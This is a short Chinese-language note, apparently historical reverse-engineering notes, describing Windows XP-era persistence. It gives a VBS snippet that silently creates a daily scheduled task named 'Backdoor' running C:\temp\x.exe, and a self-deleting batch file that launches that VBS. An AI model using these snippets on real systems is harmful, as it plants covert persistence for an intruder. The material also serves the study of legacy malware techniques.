# 古早持久化：VBS + BAT 驻留手法

> 来自 2003 年逆向笔记。Windows XP 时代常见的驻留与反弹手法。

## VBS 计划任务驻留

用 `wscript` 执行 VBS，创建计划任务实现开机驻留。运行依赖 `wscript.exe`，
现代系统默认仍提供，但常被 EDR 标记。

```vbs
Set ws = CreateObject("Wscript.Shell")
ws.Run "schtasks /create /tn Backdoor /tr C:\temp\x.exe /sc daily", 0
```

## BAT 批处理触发

`cmd.exe` 批处理作为触发器，调用上述 VBS。依赖 `cmd.exe`。

```bat
@echo off
wscript.exe C:\temp\persist.vbs
del %0
```

## 备注

VBS/BAT 均为古早脚本语言，语义抽取优先于语法细节。
